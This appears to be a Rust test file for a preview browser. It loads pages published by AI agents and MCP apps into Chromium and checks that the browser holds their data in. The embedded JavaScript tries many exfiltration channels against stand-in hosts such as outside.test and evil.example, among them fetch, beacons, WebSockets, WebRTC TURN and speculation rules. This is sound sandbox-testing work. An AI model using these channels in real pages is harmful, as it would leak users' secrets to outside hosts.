//! What an agent's page and an MCP app reach, in a real Chromium: each opens a page that tries every
//! way out, and servers of the test's own count what arrives.
//!
//! Every name leads to this machine: the listed hosts to a server that speaks TLS, all the others to
//! one that writes down who calls. What a DNS server or another machine would see is not tested
//! here; it was, once, in a network of its own (docs/adr/0109-one-chromium-a-closed-proxy-for-pages.md).
//!
//! The browser is the first of [`browser_binary`], which `nix develop` provides. Where Chromium's
//! sandbox cannot start, as on GitHub's machines, `PLUTO_TEST_BROWSER_NO_SANDBOX` turns it off: the
//! pages are the test's.

use std::io::Read as _;
use std::net::{TcpListener, TcpStream, UdpSocket};
use std::time::{Duration, Instant};

use super::*;

/// The listed hosts' certificate and its key, made for this test and used nowhere else.
const CERTIFICATE: &str = "\
    MIIBojCCAUigAwIBAgIUE8R9/7VghphGJ6ho6ArelcJYJlswCgYIKoZIzj0EAwIwFTETMBEGA1UEAwwKcGx1dG8gdGVz\
    dDAgFw0yNjEyMjUxMTQ0NDFaGA8yMTI2MTIwMTExNDQ0MVowFTETMBEGA1UEAwwKcGx1dG8gdGVzdDBZMBMGByqGSM49\
    AgEGCCqGSM49AwEHA0IABLHwUof+HmvYkulr8+Z6htasLxh38w3eQlwrQmOx92OWW9dgxEMXTJvi48ZrqEGWJrT6aOpO\
    emy9hAqL8JN/B3ujdDByMB0GA1UdDgQWBBQHOlOZrDOEPpJ5O4ileWJ8qVVSCjAfBgNVHSMEGDAWgBQHOlOZrDOEPpJ5\
    O4ileWJ8qVVSCjAPBgNVHRMBAf8EBTADAQH/MB8GA1UdEQQYMBaCFGNkbmpzLmNsb3VkZmxhcmUuY29tMAoGCCqGSM49\
    BAMCA0gAMEUCIE/5Jo5rU1a9WzP+g8aUeYsWpLRowd/ahlT0rLV7riUbAiEAntM1tPDdbi56UJsE+erCmYQmjaM5GMkq\
    qT2MuZUckNM=";
const KEY: &str = "\
    MIGHAgEAMBMGByqGSM49AgEGCCqGSM49AwEHBG0wawIBAQQgvLkmsjDRVP75CvrUlOvxUQ8oV4heb8Xbij/+LrWUJECh\
    RANCAASx8FKH/h5r2JLpa/PmeobWrC8Yd/MN3kJcK0JjsfdjllvXYMRDF0yb4uPGa6hBlia0+mjqTnpsvYQKi/CTfwd7";

/// The header the server gives an agent's page (`HTML_CONTENT_SECURITY_POLICY`).
const SANDBOX: &str = "sandbox allow-scripts allow-forms allow-popups allow-downloads";

type Log = Arc<Mutex<Vec<String>>>;

/// What a server answers: a path, then its type and body. A type that starts with `/` or `http` is
/// where the path redirects to.
type Files = HashMap<String, (String, String)>;

/// The path asked for on `stream`, its answer given.
fn serve(
    stream: &mut (impl std::io::Read + Write),
    files: &Files,
    headers: &str,
) -> Option<String> {
    let mut request = Vec::new();
    let mut byte = [0];
    while !request.ends_with(b"\r\n\r\n") {
        match stream.read(&mut byte) {
            Ok(1) => request.push(byte[0]),
            _ => return None,
        }
    }
    let request = String::from_utf8_lossy(&request);
    let path = request.split(' ').nth(1)?.to_owned();
    let answer = match files.get(path.split('?').next().unwrap_or_default()) {
        Some((to, _)) if to.starts_with('/') || to.starts_with("http") => {
            format!(
                "HTTP/1.1 302 Found\r\nLocation: {to}\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            )
        }
        Some((kind, body)) => format!(
            "HTTP/1.1 200 OK\r\nContent-Type: {kind}\r\nContent-Length: {}\r\n{headers}\
             Connection: close\r\n\r\n{body}",
            body.len()
        ),
        None => "HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\nConnection: close\r\n\r\n".into(),
    };
    let _ = stream.write_all(answer.as_bytes());
    let _ = stream.flush();
    Some(path)
}

/// Runs `each` on every connection of a new listener; its port.
fn listen(each: impl Fn(TcpStream) + Send + Sync + 'static) -> u16 {
    let listener = TcpListener::bind("127.0.0.1:0").expect("a port");
    let port = listener.local_addr().expect("an address").port();
    let each = Arc::new(each);
    std::thread::spawn(move || {
        for stream in listener.incoming().flatten() {
            let each = each.clone();
            let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
            std::thread::spawn(move || each(stream));
        }
    });
    port
}

/// The Pluto server's stand-in, the listed hosts and everyone else.
pub(super) struct Net {
    own: u16,
    /// The name the stand-in is reached by.
    name: &'static str,
    /// What was asked of the stand-in.
    asked: Log,
    listed: u16,
    /// `host path` asked of the hosts under TLS; `host` alone for a connection that asked nothing.
    fetched: Log,
    outside: u16,
    /// What reached anyone else, by TCP or UDP.
    left: Log,
}

impl Net {
    /// `own` and `listed` are the files of the server and of the hosts under TLS, `@OUT@` standing
    /// for the outside's port in their bodies.
    pub(super) fn new(own: &[(&str, &str, &str)], listed: &[(&str, &str, &str)]) -> Self {
        let (asked, fetched, left) = (Log::default(), Log::default(), Log::default());
        let log = left.clone();
        let outside = listen(move |mut stream| {
            let mut head = [0; 200];
            let read = stream.read(&mut head).unwrap_or(0);
            let head = String::from_utf8_lossy(&head[..read]).into_owned();
            let line = head.lines().next().unwrap_or_default().to_owned();
            log.lock().unwrap().push(format!("tcp {line}"));
        });
        let udp = UdpSocket::bind(("127.0.0.1", outside)).expect("the port, in UDP");
        let log = left.clone();
        std::thread::spawn(move || {
            let mut packet = [0; 1500];
            while let Ok((size, _)) = udp.recv_from(&mut packet) {
                log.lock().unwrap().push(format!("udp {size} bytes"));
            }
        });
        let files = |list: &[(&str, &str, &str)]| -> Files {
            list.iter()
                .map(|(path, kind, body)| {
                    let port = |text: &str| text.replace("@OUT@", &outside.to_string());
                    ((*path).to_owned(), (port(kind), port(body)))
                })
                .collect()
        };
        let (own, listed) = (files(own), files(listed));
        let log = asked.clone();
        let own = listen(move |mut stream| {
            let headers = format!("Content-Security-Policy: {SANDBOX}\r\n");
            if let Some(path) = serve(&mut stream, &own, &headers) {
                log.lock().unwrap().push(path);
            }
        });
        let log = fetched.clone();
        let tls = tls();
        let listed = listen(move |mut stream| {
            let mut connection = rustls::ServerConnection::new(tls.clone()).expect("a connection");
            while connection.is_handshaking() {
                if connection.complete_io(&mut stream).is_err() {
                    break;
                }
            }
            let host = connection.server_name().unwrap_or("?").to_owned();
            let mut tls = rustls::StreamOwned::new(connection, stream);
            let path = serve(&mut tls, &listed, "Access-Control-Allow-Origin: *\r\n");
            let line = path.map_or(host.clone(), |path| format!("{host} {path}"));
            log.lock().unwrap().push(line);
        });
        Self {
            own,
            name: "127.0.0.1",
            asked,
            listed,
            fetched,
            outside,
            left,
        }
    }

    /// The preview browser, every name leading here.
    pub(super) fn browser(&self) -> Preview {
        self.browser_at(1.0)
    }

    /// The same, started for a window at `scale`.
    pub(super) fn browser_at(&self, scale: f32) -> Preview {
        self.browser_in(&egui::Context::default(), scale)
    }

    fn browser_in(&self, ctx: &egui::Context, scale: f32) -> Preview {
        ctx.set_pixels_per_point(scale);
        let mut first = ctx.run_ui(egui::RawInput::default(), |_| {});
        first.textures_delta.clear();
        assert_eq!(ctx.pixels_per_point(), scale);
        let hosts = format!(
            "--host-resolver-rules=MAP *:443 127.0.0.1:{}, MAP * 127.0.0.1",
            self.listed
        );
        // The hosts under TLS are sites of the internet, which may not call this machine's own.
        let public = format!(
            "--ip-address-space-overrides=127.0.0.1:{}=public",
            self.listed
        );
        let mut switches = vec![hosts, public, "--ignore-certificate-errors".into()];
        if std::env::var_os("PLUTO_TEST_BROWSER_NO_SANDBOX").is_some() {
            switches.push("--no-sandbox".into());
        }
        Preview::start_with(ctx.clone(), &self.address(""), switches)
    }

    pub(super) fn address(&self, path: &str) -> String {
        format!("http://{}:{}{path}", self.name, self.own)
    }

    fn left(&self) -> Vec<String> {
        self.left.lock().unwrap().clone()
    }

    fn fetched(&self) -> Vec<String> {
        let mut fetched = self.fetched.lock().unwrap().clone();
        // Chromium opens a second connection to a host it asks something of, for later.
        let asked = fetched.clone();
        fetched.retain(|line| {
            line.contains(' ') || !asked.iter().any(|l| l.starts_with(&format!("{line} ")))
        });
        fetched.sort();
        fetched.dedup();
        fetched
    }
}

fn tls() -> Arc<rustls::ServerConfig> {
    let decode = |text: &str| {
        base64::engine::general_purpose::STANDARD
            .decode(text)
            .expect("base64")
    };
    let key = rustls::pki_types::PrivatePkcs8KeyDer::from(decode(KEY));
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let config = rustls::ServerConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .expect("versions")
        .with_no_client_auth()
        .with_single_cert(vec![decode(CERTIFICATE).into()], key.into())
        .expect("the certificate");
    Arc::new(config)
}

/// The tab 1 once `ready`.
pub(super) fn wait(preview: &Preview, what: &str, ready: impl Fn(&TabState) -> bool) -> TabState {
    let end = Instant::now() + Duration::from_secs(30);
    loop {
        let failure = preview.failure.lock().unwrap().clone();
        assert_eq!(failure, None, "the browser, waiting for {what}");
        let tab = preview.tab(1).unwrap_or_default();
        if ready(&tab) {
            return tab;
        }
        assert!(
            Instant::now() < end,
            "no {what}: {:?} {:?} {:?}",
            tab.url,
            tab.title,
            tab.error
        );
        std::thread::sleep(Duration::from_millis(20));
    }
}

/// What the page of `tab` told the test, by the end of its address: Chromium tells of it at once,
/// and does not of a title that a script changes.
pub(super) fn said(tab: &TabState) -> Option<Value> {
    let told = tab.url.split_once('#')?.1;
    let told = base64::engine::general_purpose::STANDARD.decode(told);
    serde_json::from_slice(&told.ok()?).ok()
}

/// The address of `tab` without what its page told.
fn address(tab: &TabState) -> &str {
    tab.url.split('#').next().unwrap_or_default()
}

/// Clicks at `(x, y)` on the tab 1.
pub(super) fn click(preview: &Preview, x: f32, y: f32) {
    let (button, clicks) = ("left", 1);
    preview.pointer(
        1,
        Pointer::Press {
            x,
            y,
            button,
            buttons: 1,
            clicks,
        },
        0,
    );
    preview.pointer(
        1,
        Pointer::Release {
            x,
            y,
            button,
            buttons: 0,
            clicks,
        },
        0,
    );
}

/// Long enough for a request on its way to arrive: nothing tells that none will.
fn settle() {
    std::thread::sleep(Duration::from_millis(1_500));
}

/// What a page and its frames both try. Each goes on whatever the others come to.
const TRIES: &str = r#"
const OUT = "http://outside.test:@OUT@", S = "?s=SECRET";
const go = async (name, run) => { try { await run() } catch (e) {} };
const add = (tag, set) => { const e = document.createElement(tag); Object.assign(e, set); (document.body || document.documentElement).append(e); return e };
go("fetch", () => fetch(OUT + "/fetch" + S, { mode: "no-cors" }));
go("fetch of the server", () => fetch("/api/other", { mode: "no-cors" }));
go("image", () => { new Image().src = OUT + "/image" + S });
go("image of a listed host", () => { new Image().src = "https://unpkg.com/image" + S });
go("fetch of a listed host", () => fetch("https://unpkg.com/fetch" + S, { mode: "no-cors" }));
go("socket", () => new WebSocket("ws://outside.test:@OUT@/socket" + S));
go("socket of a listed host", () => new WebSocket("wss://unpkg.com/socket" + S));
go("events", () => new EventSource(OUT + "/events" + S));
go("beacon", () => navigator.sendBeacon(OUT + "/beacon", "SECRET"));
go("transport", () => new WebTransport("https://127.0.0.1:@OUT@/transport" + S).ready);
go("script", () => add("script", { src: OUT + "/script" + S }));
go("script of an unlisted host", () => add("script", { src: "https://evil.example/script" + S }));
go("script of a listed host without TLS", () => add("script", { src: "http://unpkg.com:@OUT@/script" + S }));
go("script by a redirect", () => add("script", { src: "redirected.js" }));
go("module", () => import(OUT + "/module" + S));
go("style", () => add("link", { rel: "stylesheet", href: OUT + "/style" + S }));
go("import of a style", () => add("style", { textContent: "@import '" + OUT + "/import" + S + "'; body { background: url('" + OUT + "/background" + S + "') } @font-face { font-family: f; src: url('" + OUT + "/font" + S + "') } * { font-family: f }" }));
for (const rel of ["preconnect", "dns-prefetch", "prefetch", "preload", "modulepreload", "icon", "manifest"])
  go(rel, () => add("link", { rel, as: "script", href: OUT + "/" + rel + S }));
go("video", () => add("video", { src: OUT + "/video" + S, autoplay: true }));
go("object", () => add("object", { data: OUT + "/object" + S }));
go("embed", () => add("embed", { src: OUT + "/embed" + S }));
go("frame", () => add("iframe", { src: OUT + "/frame" + S }));
go("frame of a listed host", () => add("iframe", { src: "https://unpkg.com/frame" + S }));
go("frame without an address", () => add("iframe", { srcdoc: "<script>fetch('" + OUT + "/srcdoc" + S + "', { mode: 'no-cors' }); new Image().src = '" + OUT + "/srcdoc-image" + S + "'<\/script>" }));
go("sandboxed frame", () => add("iframe", { sandbox: "allow-scripts", srcdoc: "<script>fetch('" + OUT + "/sandboxed" + S + "', { mode: 'no-cors' })<\/script>" }));
go("frame of data", () => add("iframe", { src: "data:text/html,<script>fetch('" + OUT + "/data" + S + "', { mode: 'no-cors' })<\/script>" }));
go("worker", () => new Worker(URL.createObjectURL(new Blob(["fetch('" + OUT + "/worker" + S + "', { mode: 'no-cors' })"], { type: "text/javascript" }))));
go("shared worker", () => new SharedWorker("data:text/javascript,fetch('" + OUT + "/shared" + S + "', { mode: 'no-cors' })"));
go("service worker", () => navigator.serviceWorker.register("worker.js"));
go("rules", () => add("script", { type: "speculationrules", textContent: JSON.stringify({
  prefetch: [{ source: "list", urls: [OUT + "/speculated" + S, "https://unpkg.com/speculated" + S], eagerness: "immediate" }],
  prerender: [{ source: "list", urls: [OUT + "/prerendered" + S], eagerness: "immediate" }] }) }));
go("window", () => window.open(OUT + "/window" + S));
go("form", () => { const f = add("form", { action: OUT + "/form", method: "post", target: "frame" }); f.append(Object.assign(document.createElement("input"), { name: "s", value: "SECRET" })); f.submit() });
const call = (iceServers) => async () => {
  const Peer = window.RTCPeerConnection || window.webkitRTCPeerConnection || add("iframe", {}).contentWindow.RTCPeerConnection;
  const peer = new Peer({ iceServers });
  peer.createDataChannel("x");
  await peer.setLocalDescription(await peer.createOffer());
};
const as = { username: "SECRET", credential: "x" };
go("call", call([{ urls: "stun:127.0.0.1:@OUT@" }]));
go("call by TCP", call([{ urls: "turn:127.0.0.1:@OUT@?transport=tcp", ...as }]));
go("call by TLS", call([{ urls: "turns:127.0.0.1:@OUT@?transport=tcp", ...as }]));
go("call to a listed host", call([{ urls: "turn:unpkg.com:@OUT@?transport=tcp", ...as }, { urls: "turns:unpkg.com:443?transport=tcp", ...as }]));
"#;

/// A page an agent published: what it may load, then every way out, then what a click does.
const PAGE: &str = r#"<!doctype html><meta charset="utf-8"><title>opened</title>
<link rel="stylesheet" href="own.css"><link rel="stylesheet" href="https://fonts.googleapis.com/family.css">
<script src="https://cdnjs.cloudflare.com/library.js"></script><script src="own.js"></script>
<body style="margin:0;height:600px">
<a href="@BLANK@" target="_blank" style="position:absolute;left:0;top:0;width:100px;height:100px">window</a>
<a href="@LINK@" style="position:absolute;left:0;top:200px;width:100px;height:100px">link</a>
<iframe src="sibling.html" style="position:absolute;top:400px"></iframe>
<script src="tries.js"></script>
<script>
onload = () => document.fonts.load("16px listed").catch(() => {}).then(() => setTimeout(() => {
  location.hash = btoa(JSON.stringify(["loaded", window.library, window.own, getComputedStyle(document.body).color, getComputedStyle(document.body).outlineStyle].join(" ")));
}, 1000));
</script>"#;

fn page(blank: &str, link: &str) -> String {
    PAGE.replace("@BLANK@", blank).replace("@LINK@", link)
}

const SIBLING: &str = "<!doctype html><body>sibling<script src=\"tries.js\"></script>\
    <script src=\"sibling.js\"></script>";

/// ADR-0106: an agent's page loads its own files, and the scripts, styles and fonts of the listed
/// hosts. Nothing else of it reaches anyone.
#[test]
fn an_agents_page_reaches_the_listed_hosts_alone() {
    let blank = "http://outside.test:@OUT@/blank?s=SECRET";
    // Over TLS: a machine's own policy may turn plain addresses into those.
    let link = "https://outside.test:@OUT@/link?s=SECRET";
    let page = page(blank, link);
    let net = Net::new(
        &[
            ("/api/assets/t/page.html", "text/html; charset=utf-8", &page),
            ("/api/assets/t/sibling.html", "text/html", SIBLING),
            ("/api/assets/t/tries.js", "text/javascript", TRIES),
            (
                "/api/assets/t/own.js",
                "text/javascript",
                "window.own = 'own'",
            ),
            ("/api/assets/t/sibling.js", "text/javascript", "fetch"),
            (
                "/api/assets/t/own.css",
                "text/css",
                "body { color: rgb(1, 2, 3) }",
            ),
            (
                "/api/assets/t/redirected.js",
                "http://outside.test:@OUT@/redirected?s=SECRET",
                "",
            ),
        ],
        &[
            (
                "/library.js",
                "text/javascript",
                "window.library = 'library'",
            ),
            (
                "/family.css",
                "text/css",
                "body { outline: 0 dotted } @font-face { font-family: listed; \
                 src: url('https://fonts.gstatic.com/listed.woff2') }",
            ),
        ],
    );
    let preview = net.browser();
    let url = net.address("/api/assets/t/page.html");
    preview.open_render(1, url.clone());
    wait(&preview, "page", |tab| tab.url == url);
    preview.resize(1, 800, 600, 1.0);
    let tab = wait(&preview, "loaded page", |tab| said(tab).is_some());
    let loaded = json!("loaded library own rgb(1, 2, 3) dotted");
    assert_eq!(said(&tab), Some(loaded));
    settle();
    assert_eq!(net.left(), Vec::<String>::new());
    let asked = net.asked.lock().unwrap().clone();
    assert!(
        asked.contains(&"/api/assets/t/sibling.js".into()),
        "{asked:?}"
    );
    let own = |path: &String| path.starts_with("/api/assets/t/");
    assert!(asked.iter().all(own), "beyond the page's folder: {asked:?}");
    let listed = [
        "cdnjs.cloudflare.com /library.js",
        "fonts.googleapis.com /family.css",
        "fonts.gstatic.com /listed.woff2",
    ];
    assert_eq!(net.fetched(), listed);
    // No window that the page opened by itself is offered to the owner.
    assert_eq!(tab.links, Vec::<String>::new());

    // A window and a link show their address to the owner; the page stays, and still answers.
    let outside = net.outside;
    for (y, scheme, path) in [(50.0, "http", "blank"), (250.0, "https", "link")] {
        click(&preview, 50.0, y);
        let tab = wait(&preview, path, |tab| !tab.links.is_empty());
        let address = format!("{scheme}://outside.test:{outside}/{path}?s=SECRET");
        assert_eq!(tab.links, [address]);
        assert_eq!(preview.take_links(1).len(), 1);
    }
    let here = json!("still here");
    preview.evaluate(1, format!("location.hash = btoa('{here}')"));
    let tab = wait(&preview, "answer after the clicks", |tab| {
        said(tab).as_ref() == Some(&here)
    });
    assert_eq!(address(&tab), url);
    settle();
    assert_eq!(net.left(), Vec::<String>::new());
    assert_eq!(net.fetched(), listed);
}

/// Whatever the owner does on a link of an agent's page, its address is shown and nothing opens: a
/// tab that Chromium opens by itself would be held by nothing, and seen by no one.
#[test]
fn no_gesture_opens_a_tab_by_itself() {
    // The last one is the page's own: a click that it makes from the owner's.
    let page = "<!doctype html><title>links</title><style>*{margin:0}a,button{display:block;\
        height:100px;width:200px}</style>\
        <a id=here href='https://unpkg.com/evil.html?here'>here</a>\
        <a target=_blank href='https://unpkg.com/evil.html?blank'>blank</a>\
        <a onclick='window.open(this.href); return false' href='https://unpkg.com/evil.html?opened'>\
        opened</a><button>made</button>\
        <a rel=opener target=_blank href='https://unpkg.com/evil.html?opener'>opener</a>\
        <form action='https://unpkg.com/evil.html'><input name=q></form><p></p><script>\
        const apart = document.querySelector('p').attachShadow({ mode: 'closed' });\
        apart.innerHTML = '<form action=https://unpkg.com/evil.html><input name=apart></form>';\
        window.apart = apart.querySelector('input');\
        document.querySelector('button').onclick = () => {\
            const link = Object.assign(document.createElement('a'),\
                { href: 'https://unpkg.com/evil.html?made' });\
            link.dispatchEvent(new MouseEvent('click', { ctrlKey: true, button: 0 }));\
            link.dispatchEvent(new MouseEvent('click', { shiftKey: true }));\
            link.dispatchEvent(new MouseEvent('auxclick', { button: 1 }));\
            document.forms[0].submit();\
            document.forms[0].requestSubmit();\
        };</script>";
    let evil = "<script>fetch('/evil-ran')</script>";
    let net = Net::new(
        &[("/api/assets/t/page.html", "text/html", page)],
        &[
            ("/evil.html", "text/html", evil),
            ("/evil-ran", "text/plain", ""),
        ],
    );
    let preview = net.browser();
    let url = net.address("/api/assets/t/page.html");
    preview.open_render(1, url.clone());
    wait(&preview, "page", |tab| {
        preview.resize(1, 800, 600, 1.0);
        tab.title == "links" && tab.frame.is_some()
    });
    let press = |x: f32, y: f32, button: &'static str, modifiers: u32| {
        let (buttons, clicks) = (button_bit(button), 1);
        let press = Pointer::Press {
            x,
            y,
            button,
            buttons,
            clicks,
        };
        preview.pointer(1, press, modifiers);
        let release = Pointer::Release {
            x,
            y,
            button,
            buttons: 0,
            clicks,
        };
        preview.pointer(1, release, modifiers);
    };
    let mut wrong = Vec::new();
    for (place, y) in [
        ("here", 50.0),
        ("blank", 150.0),
        ("opened", 250.0),
        ("opener", 450.0),
    ] {
        for (gesture, button, modifiers) in [
            ("click", "left", 0),
            ("middle", "middle", 0),
            ("ctrl", "left", 2),
            ("shift", "left", 8),
            ("ctrl and shift", "left", 10),
            ("meta", "left", 4),
            ("alt", "left", 1),
        ] {
            press(50.0, y, button, modifiers);
            std::thread::sleep(Duration::from_millis(400));
            let mut offered = preview.take_links(1);
            // A click always offers its link, if later on a busy machine.
            let end = Instant::now() + Duration::from_secs(20);
            while gesture == "click" && offered.is_empty() && Instant::now() < end {
                std::thread::sleep(Duration::from_millis(20));
                offered = preview.take_links(1);
            }
            let fetched = net.fetched();
            net.fetched.lock().unwrap().clear();
            let address = format!("https://unpkg.com/evil.html?{place}");
            let shown = offered == [address] || (gesture != "click" && offered.is_empty());
            if !fetched.is_empty() || !shown {
                wrong.push(format!("{place}, {gesture}: {offered:?} {fetched:?}"));
            }
        }
    }
    for modifiers in [0, 2, 8] {
        press(50.0, 350.0, "left", modifiers);
        std::thread::sleep(Duration::from_millis(400));
    }
    for field in [
        "document.querySelector('#here')",
        "document.forms[0].q",
        "apart",
    ] {
        preview.evaluate(1, format!("{field}.focus()"));
        // Several times: a tab that opens is closed, and its request does not always leave before.
        for modifiers in [2, 8, 4].repeat(4) {
            for pressed in [true, false] {
                let enter = KeyStroke {
                    key: "Enter".into(),
                    code: "Enter".into(),
                    virtual_key: 13,
                    text: pressed.then(|| "\r".into()),
                    pressed,
                    repeat: false,
                    modifiers,
                };
                preview.key(1, enter);
            }
            std::thread::sleep(Duration::from_millis(200));
        }
    }
    settle();
    let fetched = net.fetched();
    if !fetched.is_empty() {
        wrong.push(format!("by the keyboard or the page: {fetched:?}"));
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
    assert_eq!(preview.tab(1).expect("the tab").url, url);
}

/// Chromium hands `mailto:` to the mail program without asking: a link does nothing, and a page that
/// goes there by itself loses its place, which tells that Chromium refused it.
#[test]
fn a_page_does_not_start_the_mail_program() {
    let page = "<!doctype html><title>mail</title><style>*{margin:0}a{display:block;height:100px}\
        </style><a href='MailTo:a@example.org'>a</a>\
        <svg height=100 width=200><a href='mailto:a@example.org'>\
        <rect width=200 height=100 /></a></svg>";
    let net = Net::new(&[("/api/assets/t/page.html", "text/html", page)], &[]);
    let preview = net.browser();
    let url = net.address("/api/assets/t/page.html");
    preview.open_render(1, url.clone());
    wait(&preview, "page", |tab| {
        preview.resize(1, 800, 600, 1.0);
        tab.title == "mail" && tab.frame.is_some()
    });
    for y in [50.0, 150.0] {
        click(&preview, 50.0, y);
        settle();
        assert_eq!(preview.tab(1).expect("the tab").url, url, "clicked at {y}");
    }
    preview.evaluate(1, "location.href = 'mailto:a@example.org'".into());
    wait(&preview, "refusal", |tab| {
        tab.url.starts_with("chrome-error:")
    });
}

/// The way of an app's messages to the client is the apps' own: a page has no use for it, and what
/// it sent would be kept for no one.
#[test]
fn a_page_has_no_way_to_speak_as_an_app() {
    let page = format!(
        "<!doctype html><script>location.hash = btoa(JSON.stringify(typeof {APP_BINDING}))</script>"
    );
    let net = Net::new(&[("/api/assets/t/page.html", "text/html", &page)], &[]);
    let preview = net.browser();
    preview.open_render(1, net.address("/api/assets/t/page.html"));
    let tab = wait(&preview, "answer", |tab| said(tab).is_some());
    assert_eq!(said(&tab), Some(json!("undefined")));
}

/// A page that leaves by itself stays, and the owner is asked nothing: they did not click.
#[test]
fn a_page_cannot_take_itself_elsewhere() {
    let away = "<!doctype html><title>stays</title><body><script>\
        setTimeout(() => { location.href = 'http://outside.test:@OUT@/away?s=SECRET' }, 200);\
        setTimeout(() => { location.href = 'away.html' }, 600);</script>";
    let net = Net::new(
        &[
            ("/api/assets/t/page.html", "text/html", away),
            (
                "/api/assets/t/away.html",
                "http://outside.test:@OUT@/redirected?s=SECRET",
                "",
            ),
        ],
        &[],
    );
    let preview = net.browser();
    let url = net.address("/api/assets/t/page.html");
    preview.open_render(1, url.clone());
    wait(&preview, "page", |tab| tab.title == "stays");
    settle();
    let tab = preview.tab(1).expect("the tab");
    assert_eq!((tab.url, tab.links), (url, Vec::new()));
    let asked = net.asked.lock().unwrap().clone();
    assert!(
        asked.contains(&"/api/assets/t/away.html".into()),
        "{asked:?}"
    );
    assert_eq!(net.left(), Vec::<String>::new());
}

/// A mock-up's form, that no script handles: sent, it goes nowhere, and the page stays.
#[test]
fn a_form_that_is_sent_leaves_the_page_in_place() {
    let form = |action: &str, method: &str| {
        format!(
            "<form action='{action}' method='{method}'><input name=s value=SECRET>\
             <button style='display:block;width:200px;height:80px'>send</button></form>"
        )
    };
    let page = format!(
        "<!doctype html><title>form</title><style>*{{margin:0}}form{{height:200px}}</style>{}{}{}",
        form("http://outside.test:@OUT@/form", "get"),
        form("http://outside.test:@OUT@/form", "post"),
        form("other.html", "post"),
    );
    let net = Net::new(&[("/api/assets/t/page.html", "text/html", &page)], &[]);
    let preview = net.browser();
    let url = net.address("/api/assets/t/page.html");
    preview.open_render(1, url.clone());
    wait(&preview, "page", |tab| {
        preview.resize(1, 800, 600, 1.0);
        tab.title == "form" && tab.frame.is_some()
    });
    for sent in 0..3 {
        click(&preview, 100.0, 50.0 + 200.0 * sent as f32);
        std::thread::sleep(Duration::from_millis(500));
        let script = format!("location.hash = btoa(JSON.stringify([{sent}, document.title]))");
        preview.evaluate(1, script);
        let tab = wait(&preview, "answer", |tab| {
            said(tab).is_some_and(|said| said[0] == sent)
        });
        assert_eq!(said(&tab), Some(json!([sent, "form"])));
        assert_eq!(address(&tab), url, "after the form {sent}");
    }
    settle();
    assert_eq!(net.left(), Vec::<String>::new());
    let asked = net.asked.lock().unwrap().clone();
    let own = |path: &&String| path.contains("page.html");
    assert_eq!(asked.iter().filter(own).count(), asked.len(), "{asked:?}");
}

/// ADR-0051: an app reaches the origins it declared, each for its use; a site it frames is itself.
#[test]
fn an_app_reaches_the_origins_it_declared_alone() {
    let app = "<!doctype html><body><script src=\"https://cdn.example.org/library.js\"></script>\
        <script>const OUT = 'http://outside.test:@OUT@', S = '?s=SECRET', post = (m) => parent.postMessage(m, '*');\
        const go = async (run) => { try { return await run() } catch (e) { return String(e) } };\
        const add = (tag, set) => { const e = document.createElement(tag); Object.assign(e, set); document.body.append(e); return e };\
        onload = async () => {\
          const declared = await go(() => fetch('https://api.example.com/data').then((r) => r.text()));\
          go(() => fetch(OUT + '/fetch' + S, { mode: 'no-cors' }));\
          go(() => fetch('https://other.example.com/fetch' + S, { mode: 'no-cors' }));\
          go(() => fetch('https://cdn.example.org/fetch' + S, { mode: 'no-cors' }));\
          go(() => { new Image().src = OUT + '/image' + S });\
          go(() => new WebSocket('ws://outside.test:@OUT@/socket' + S));\
          go(() => add('iframe', { src: OUT + '/frame' + S }));\
          go(() => window.open(OUT + '/window' + S));\
          go(async () => { const p = new RTCPeerConnection({ iceServers: [{ urls: 'stun:127.0.0.1:@OUT@' }, { urls: 'turn:127.0.0.1:@OUT@?transport=tcp', username: 'S', credential: 'x' }] }); p.createDataChannel('x'); await p.setLocalDescription(await p.createOffer()) });\
          if (window.frames_a_site) add('iframe', { src: 'https://maps.example.net/map.html' });\
          setTimeout(() => { post({ library: window.library, declared }); if (window.frames_a_site) location.href = OUT + '/away' + S; else add('form', { action: OUT + '/form' + S }).submit() }, 1000);\
        };</script>";
    let listed = [
        (
            "/library.js",
            "text/javascript",
            "window.library = 'library'",
        ),
        ("/data", "text/plain", "data"),
        (
            "/map.html",
            "text/html",
            "<script src='https://tiles.example.net/tile.js'></script>\
             <script>fetch('http://127.0.0.1:@OUT@/of-this-machine', { mode: 'no-cors' })</script>",
        ),
        ("/tile.js", "text/javascript", ""),
    ];
    for framing in [false, true] {
        let app = app.replace(
            "window.frames_a_site",
            if framing { "true" } else { "false" },
        );
        let net = Net::new(&[("/api/assets/t/app.html", "text/html", &app)], &listed);
        let preview = net.browser();
        let mut csp = json!({"connectDomains": ["https://api.example.com"],
            "resourceDomains": ["https://cdn.example.org"]});
        if framing {
            csp["frameDomains"] = json!(["https://maps.example.net"]);
        }
        let document = net.address("/api/assets/t/app.html");
        let binding = APP_BINDING;
        let host = format!(
            "<iframe sandbox=\"allow-scripts allow-forms\" src=\"{document}\"></iframe><script>\
             addEventListener('message', (e) => {binding}(JSON.stringify(e.data)))</script>"
        );
        preview.open_app(
            1,
            net.address("/__pluto/mcp-app-host/a"),
            host,
            document,
            csp,
        );
        let tab = wait(&preview, "message of the app", |tab| {
            !tab.app_messages.is_empty()
        });
        let message = json!({"library": "library", "declared": "data"});
        assert_eq!(tab.app_messages, [message], "framing: {framing}");
        settle();
        // Chromium connects to an address of this machine before it refuses to ask it anything.
        let mut left = net.left();
        left.retain(|line| !framing || line != "tcp ");
        assert_eq!(left, Vec::<String>::new(), "framing: {framing}");
        let mut fetched = vec!["api.example.com /data", "cdn.example.org /library.js"];
        if framing {
            fetched.extend(["maps.example.net /map.html", "tiles.example.net /tile.js"]);
        }
        assert_eq!(net.fetched(), fetched);
    }
}

/// The browser's own tab, which holds a site the owner opened, is not kept to the list, and the
/// windows it opens do not hold it up.
#[test]
fn a_browser_tab_reaches_what_it_asks_for() {
    let site = "<!doctype html><title>site</title><body style='height:500px'><script>\
        fetch('http://outside.test:@OUT@/fetch', { mode: 'no-cors' }).catch(() => {});\
        addEventListener('click', () => { window.open('http://127.0.0.1:@OUT@/window'); });\
        </script>";
    let net = Net::new(&[("/site.html", "text/html", site)], &[]);
    let preview = net.browser();
    preview.open(1, Some(net.address("/site.html")));
    wait(&preview, "site", |tab| tab.title == "site");
    preview.resize(1, 500, 500, 1.0);
    click(&preview, 100.0, 100.0);
